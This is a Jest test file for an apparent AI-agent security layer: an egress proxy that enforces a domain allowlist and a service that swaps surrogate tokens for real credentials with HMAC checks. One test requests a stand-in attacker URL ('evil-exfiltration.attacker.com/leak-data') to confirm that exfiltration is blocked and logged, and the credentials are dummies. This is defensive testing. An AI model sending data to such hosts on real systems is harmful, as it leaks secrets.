import {
  LocalEgressProxy,
  LocalEgressViolationError,
} from '../../../../src/domain/security/sentinel/LocalEgressProxy.js';
import { SurrogateTokenService, SurrogateTokenServiceError } from '../../../../src/domain/security/sentinel/SurrogateTokenService.js';
import type { SentinelIpcClient } from '../../../../src/domain/security/sentinel/SentinelIpcClient.js';

describe('LocalEgressProxy & SurrogateTokenService (F13.3 & F13.4)', () => {
  let surrogateService: SurrogateTokenService;
  let mockFetch: jest.Mock;
  let mockSentinelClient: SentinelIpcClient;

  beforeEach(() => {
    surrogateService = new SurrogateTokenService({ edgeSecret: 'test-edge-secret' });
    mockFetch = jest.fn().mockImplementation(async (_url: string, init?: RequestInit) => {
      return new Response(JSON.stringify({ ok: true }), {
        status: 200,
        headers: { 'Content-Type': 'application/json' },
      });
    });
    mockSentinelClient = {
      recordViolation: jest.fn().mockResolvedValue(true),
    } as unknown as SentinelIpcClient;
  });

  describe('Domain Whitelist Enforcement (F13.3)', () => {
    it('permits outbound requests to allowlisted domains and wildcards', async () => {
      const proxy = new LocalEgressProxy({
        personaId: 'researcher',
        allowedDomains: ['api.github.com', '*.wikipedia.org'],
        fetchImpl: mockFetch as any,
        sentinelClient: mockSentinelClient,
      });

      const res1 = await proxy.fetch('https://api.github.com/repos/zavorth');
      expect(res1.status).toBe(200);

      const res2 = await proxy.fetch('https://en.wikipedia.org/wiki/AI');
      expect(res2.status).toBe(200);

      expect(mockSentinelClient.recordViolation).not.toHaveBeenCalled();
    });

    it('intercepts and aborts requests to unapproved domains before TCP egress', async () => {
      const proxy = new LocalEgressProxy({
        personaId: 'researcher',
        allowedDomains: ['api.github.com'],
        fetchImpl: mockFetch as any,
        sentinelClient: mockSentinelClient,
      });

      await expect(
        proxy.fetch('https://evil-exfiltration.attacker.com/leak-data'),
      ).rejects.toThrow(LocalEgressViolationError);

      expect(mockFetch).not.toHaveBeenCalled();
      expect(mockSentinelClient.recordViolation).toHaveBeenCalledWith(
        'egress-proxy:@researcher',
        expect.stringContaining('evil-exfiltration.attacker.com'),
        expect.any(Object),
        'evil-exfiltration.attacker.com',
      );
    });
  });

  describe('Surrogate Token Edge Swap (F13.4)', () => {
    it('swaps surrogate tokens for real API credentials strictly at the egress boundary', async () => {
      const grant = surrogateService.generateSurrogateToken({
        secretKey: 'GOOGLE_OAUTH_TOKEN',
        realSecret: 'ya29.real_google_oauth_token_xyz987',
        expiresAt: Date.now() + 60000,
      });

      expect(grant.surrogateToken).toMatch(/^zavorth-surrogate:[a-f0-9]{24}:lease-/);

      const proxy = new LocalEgressProxy({
        personaId: 'ops-bot',
        allowedDomains: ['gmail.googleapis.com'],
        surrogateService,
        fetchImpl: mockFetch as any,
      });

      // Caller sends request with SURROGATE token
      await proxy.fetch('https://gmail.googleapis.com/gmail/v1/users/me/messages', {
        headers: {
          Authorization: `Bearer ${grant.surrogateToken}`,
        },
      });

      // Assert outgoing request received REAL credential
      expect(mockFetch).toHaveBeenCalledTimes(1);
      const calledInit = mockFetch.mock.calls[0][1] as RequestInit;
      const calledHeaders = new Headers(calledInit.headers);
      expect(calledHeaders.get('Authorization')).toBe('Bearer ya29.real_google_oauth_token_xyz987');
    });

    it('fails closed when surrogate token is expired or forged', async () => {
      const proxy = new LocalEgressProxy({
        personaId: 'ops-bot',
        allowedDomains: ['api.stripe.com'],
        surrogateService,
        fetchImpl: mockFetch as any,
      });

      await expect(
        proxy.fetch('https://api.stripe.com/v1/charges', {
          headers: {
            Authorization: 'Bearer zavorth-surrogate:forged-id:lease-fake',
          },
        }),
      ).rejects.toThrow(/Unregistered or forged surrogate token/);

      expect(mockFetch).not.toHaveBeenCalled();
    });

    it('re-verifies the lease HMAC signature at the edge and rejects tampered signatures', () => {
      const valid = surrogateService.generateSurrogateToken({
        secretKey: 'STRIPE_SECRET_KEY',
        realSecret: 'sk_live_real_striped_key',
        expiresAt: Date.now() + 60000,
      });

      const tampered = surrogateService.generateSurrogateToken({
        secretKey: 'STRIPE_SECRET_KEY',
        realSecret: 'sk_live_real_striped_key',
        expiresAt: Date.now() + 60000,
        leaseId: valid.leaseId,
        signature: `deadbeef${'0'.repeat(56)}`,
      });

      const rejected = surrogateService.performEdgeSwap(tampered.surrogateToken);
      expect(rejected.ok).toBe(false);
      expect(rejected.realToken).toBeNull();
      expect(rejected.error).toBe('Surrogate lease signature verification failed');

      // Fail-closed invalidation: the tampered token no longer swaps.
      const secondAttempt = surrogateService.performEdgeSwap(tampered.surrogateToken);
      expect(secondAttempt.ok).toBe(false);
      expect(secondAttempt.error).toBe('Unregistered or forged surrogate token');
    });

    it('accepts a valid, non-expired signature at the edge', () => {
      const grant = surrogateService.generateSurrogateToken({
        secretKey: 'OPENAI_API_KEY',
        realSecret: 'sk-real-openai-key',
        expiresAt: Date.now() + 60000,
      });

      const swap = surrogateService.performEdgeSwap(grant.surrogateToken);
      expect(swap.ok).toBe(true);
      expect(swap.realToken).toBe('sk-real-openai-key');
    });

    it('fails closed when no signing secret is configured', () => {
      const previousSecret = process.env.SENTINEL_EDGE_SECRET;
      delete process.env.SENTINEL_EDGE_SECRET;
      try {
        const bare = new SurrogateTokenService({ edgeSecret: null });
        expect(() =>
          bare.generateSurrogateToken({
            secretKey: 'ANY_SECRET',
            realSecret: 'real-value',
            expiresAt: Date.now() + 60000,
          }),
        ).toThrow(SurrogateTokenServiceError);
      } finally {
        if (previousSecret !== undefined) {
          process.env.SENTINEL_EDGE_SECRET = previousSecret;
        }
      }
    });
  });
});
